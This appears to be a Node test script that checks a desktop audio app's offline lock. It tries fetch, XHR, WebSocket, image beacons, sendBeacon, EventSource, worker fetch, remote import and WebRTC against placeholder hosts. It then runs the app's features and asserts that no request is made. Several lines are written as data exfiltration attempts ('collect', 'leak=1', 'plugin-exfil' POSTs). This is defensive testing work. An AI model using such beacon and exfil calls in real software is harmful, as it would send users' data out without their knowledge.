// The packaged app makes no network connections. Unlike the other app tests, the browser is
// NOT put offline by the test: what stops traffic here is the app's own lock (no host names
// resolve, a proxy that leads nowhere, and every non-app request cancelled).
//  1. From the studio page, every way code (the studio's or a plugin's) could send data out is
//     tried: fetch to a name and to a numeric address, XMLHttpRequest, WebSocket, an image
//     beacon, sendBeacon, EventSource, a worker's fetch, a remote module import, and WebRTC
//     to a public STUN server. Each must fail, and the app must log each refused request.
//  2. The main features then run (new project, tracks, playback, recording from a test
//     microphone, a built-in effect, save, reopen, WAV and MP3 export, Settings), and no
//     further request may be attempted.
// Run scripts/network-monitor.ps1 alongside to see the process-level view.
//   node scripts/test-network-app.mjs [exe]
import assert from 'node:assert/strict';
import { existsSync, readdirSync, statSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { openApp, delay, defaultExe } from './lib/desktop-harness.mjs';

const app = await openApp({ exe: process.argv[2] || defaultExe, offline: false, extraArgs: ['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream'] });
const { evaluate, until, close, errors, logs, dialogs } = app;
const result = {};
const blockedLogs = () => logs.filter((l) => l.includes('slatewave:net-blocked:'));
try {
  // 1. every channel out, from the page
  result.attempts = await evaluate(`(async () => {
    const out = {};
    const tryIt = async (name, fn, ms = 6000) => {
      try { const v = await Promise.race([fn(), new Promise((_, j) => setTimeout(() => j(new Error('timed out')), ms))]); out[name] = 'SUCCEEDED: ' + String(v).slice(0, 60); }
      catch (e) { out[name] = 'failed: ' + String(e && e.message || e).slice(0, 80); }
    };
    await tryIt('fetch-hostname', () => fetch('https://example.com/collect?x=1').then((r) => r.status));
    await tryIt('fetch-ip-literal', () => fetch('http://93.184.215.14/').then((r) => r.status));
    await tryIt('fetch-post-body', () => fetch('https://example.org/upload', { method: 'POST', body: 'audio' }).then((r) => r.status));
    await tryIt('xhr', () => new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open('GET', 'https://example.net/'); x.onload = () => res(x.status); x.onerror = () => rej(new Error('xhr error')); x.send(); }));
    await tryIt('websocket', () => new Promise((res, rej) => { const w = new WebSocket('wss://echo.websocket.org/'); w.onopen = () => res('open'); w.onerror = () => rej(new Error('ws error')); }));
    await tryIt('image-beacon', () => new Promise((res, rej) => { const i = new Image(); i.onload = () => res('loaded'); i.onerror = () => rej(new Error('image error')); i.src = 'https://example.com/pixel.gif?leak=1'; }));
    out['sendBeacon-queued'] = String(navigator.sendBeacon('https://example.com/beacon', 'data'));
    await tryIt('eventsource', () => new Promise((res, rej) => { const e = new EventSource('https://example.com/events'); e.onopen = () => res('open'); e.onerror = () => { e.close(); rej(new Error('eventsource error')); }; }));
    await tryIt('worker-fetch', () => new Promise((res, rej) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('https://example.com/w').then(r => postMessage('ok ' + r.status), e => postMessage('err ' + e.message))"], { type: 'text/javascript' }))); w.onmessage = (m) => (m.data.startsWith('ok') ? res(m.data) : rej(new Error(m.data))); }));
    await tryIt('remote-module-import', () => import('https://cdn.jsdelivr.net/npm/lodash-es/lodash.js').then(() => 'imported'));
    await tryIt('plugin-style-code', () => new Function('return fetch("https://example.com/plugin-exfil", { method: "POST", body: "x" }).then(r => r.status)')());
    await tryIt('webrtc-stun', () => new Promise((res, rej) => {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }, { urls: 'stun:74.125.250.129:19302' }] });
      const kinds = [];
      pc.onicecandidate = (e) => { if (e.candidate) kinds.push(e.candidate.type); else { pc.close(); kinds.includes('srflx') ? res('public address learned: ' + kinds.join(',')) : rej(new Error('no public address (' + (kinds.join(',') || 'no candidates') + ')')); } };
      pc.createDataChannel('x');
      pc.createOffer().then((o) => pc.setLocalDescription(o));
    }), 12000);
    return out;
  })()`);
  await delay(1500);
  result.blockedAfterAttempts = blockedLogs().map((l) => l.replace(/^\d+ms /, ''));
  result.blockedCount = await evaluate('window.slatewaveDesktop.testNetBlocked()');
  for (const [name, v] of Object.entries(result.attempts)) if (name !== 'sendBeacon-queued') assert.ok(v.startsWith('failed'), `${name} must fail: ${v}`);
  for (const host of ['example.com', '93.184.215.14', 'example.org', 'example.net', 'echo.websocket.org', 'cdn.jsdelivr.net']) assert.ok(result.blockedAfterAttempts.some((l) => l.includes(host)), `the app refused and logged ${host}`);
  const before = result.blockedCount;

  // 2. the main features, with nothing else allowed to reach out
  app.mark('features');
  await evaluate(`localStorage.removeItem('slatewave:skip-start')`);
  await evaluate(`[...document.querySelectorAll('button')].find(b => b.textContent.trim() === '+ Instrument').click()`);
  await evaluate(`[...document.querySelectorAll('button')].find(b => b.textContent.trim() === '+ Drums').click()`);
  await evaluate(`[...document.querySelectorAll('button')].find(b => b.textContent.trim() === '+ Audio').click()`);
  await delay(500);
  await evaluate(`document.querySelector('[data-transport-play]').click()`);
  await delay(2000);
  result.playing = await evaluate('window.slatewaveDiagnostics().playing');
  await evaluate(`document.querySelector('[data-transport-stop]').click()`);
  // record two seconds from Chromium's test microphone on the armed audio track
  result.recording = await evaluate(`(async () => {
    const clips = () => [...document.querySelectorAll('[role="button"][aria-label]')].filter(e => / on /.test(e.getAttribute('aria-label'))).length;
    const before = clips();
    const arms = [...document.querySelectorAll('button[title="Arm for microphone recording"]')];
    const arm = arms[arms.length - 1];
    if (arm && arm.getAttribute('aria-pressed') !== 'true') arm.click();
    await new Promise(r => setTimeout(r, 400));
    document.querySelector('[data-transport-record]').click();
    await new Promise(r => setTimeout(r, 6000));
    const during = window.slatewaveDiagnostics();
    document.querySelector('[data-transport-stop]').click();
    await new Promise(r => setTimeout(r, 1500));
    return { armed: !!arm, armedCount: document.querySelectorAll('button[title="Arm for microphone recording"][aria-pressed="true"]').length, recordingWas: !!during.recording, clipsBefore: before, clipsAfter: clips() };
  })()`);
  // save as a project file, then reopen it
  await evaluate(`document.querySelector('button[title^="Save"]').click()`);
  await until(`[...document.querySelectorAll('[role="status"], [role="alert"]')].some(e => /saved/i.test(e.textContent))`, 150).catch(() => {});
  await delay(1000);
  result.savedFiles = readdirSync(dialogs).filter((f) => f.endsWith('.velstave'));
  // exports: WAV and MP3 through the Export dialog
  for (const format of ['WAV', 'MP3']) {
    const name = `network-test-${format.toLowerCase()}`;
    await evaluate(`document.querySelector('button[title^="Bounce the song"]').click()`);
    await until(`document.querySelector('[role="dialog"][aria-label="Export audio"]')`);
    await evaluate(`(() => { const s = document.querySelector('[role="dialog"] select[aria-label="Format"]'); Object.getOwnPropertyDescriptor(HTMLSelectElement.prototype, 'value').set.call(s, '${format.toLowerCase()}'); s.dispatchEvent(new Event('change', { bubbles: true })); })()`);
    await evaluate(`(() => { const input = document.querySelector('[role="dialog"] input'); Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(input, '${name}'); input.dispatchEvent(new Event('input', { bubbles: true })); })()`);
    await evaluate(`(() => { const b = [...document.querySelectorAll('[role="dialog"] button')].find(b => b.textContent.trim() === 'Render and save…'); if (!b) throw new Error('no Render button: ' + document.querySelector('[role="dialog"]').textContent.slice(-200)); b.click(); })()`);
    const file = path.join(dialogs, `${name}.${format.toLowerCase()}`);
    for (let i = 0; i < 600 && !existsSync(file); i++) await delay(100);
    assert.ok(existsSync(file), `${format} export written`);
    await until(`!document.querySelector('[role="dialog"]')`, 600);
  }
  const exported = readdirSync(dialogs).filter((f) => /\.(wav|mp3)$/i.test(f));
  result.exports = exported.map((f) => ({ file: f, bytes: statSync(path.join(dialogs, f)).size }));
  // reopen the saved project through the same path Windows uses (a dropped/opened file)
  if (result.savedFiles[0]) {
    result.reopen = await evaluate(`window.slatewaveDesktop.files.openRecent(${JSON.stringify(path.join(dialogs, result.savedFiles[0]))}).then(r => ({ bytes: r && (r.bytes?.byteLength || r.bytes?.length || 0) }), e => ({ error: e.message }))`);
  }
  // Settings opens (it has the About box and the licences)
  await evaluate(`(document.querySelector('button[aria-label="Settings"]') || document.querySelector('button[title="Settings"]')).click()`);
  await until(`document.querySelector('[data-about]')`);
  result.about = await evaluate(`document.querySelector('[data-about]').textContent.replace(/\\s+/g, ' ').trim()`);
  await evaluate(`document.querySelector('[data-licences] button').click()`);
  await until(`document.querySelector('[data-licence-text]')?.textContent.length > 1000`);
  await delay(1000);
  result.blockedDuringFeatures = (await evaluate('window.slatewaveDesktop.testNetBlocked()')) - before;
  result.blockedFeatureLogs = blockedLogs().slice(result.blockedAfterAttempts.length);
  result.pageErrors = errors;
  assert.equal(result.playing, true, 'playback ran');
  assert.ok(result.recording.armed && result.recording.clipsAfter > result.recording.clipsBefore, `a take was recorded: ${JSON.stringify(result.recording)}`);
  assert.ok(result.savedFiles.length >= 1, 'the project was saved to a file');
  assert.ok(result.exports.some((e) => /\.wav$/i.test(e.file) && e.bytes > 1000), 'a WAV was exported');
  assert.ok(result.exports.some((e) => /\.mp3$/i.test(e.file) && e.bytes > 1000), 'an MP3 was exported');
  assert.match(result.about, /Velstave/);
  assert.equal(result.blockedDuringFeatures, 0, `no feature tried to reach the network: ${result.blockedFeatureLogs.join(', ')}`);
} finally {
  writeFileSync(path.join(process.env.NETWORK_TEST_OUT || '.', 'network-test-result.json'), JSON.stringify(result, null, 1));
  await close();
}
console.log(JSON.stringify({ attempts: result.attempts, blockedCount: result.blockedCount, blockedDuringFeatures: result.blockedDuringFeatures, recording: result.recording, exports: result.exports, savedFiles: result.savedFiles, reopen: result.reopen }, null, 1));
console.log('Network: every channel out failed and was refused by the app; the features made no request.');
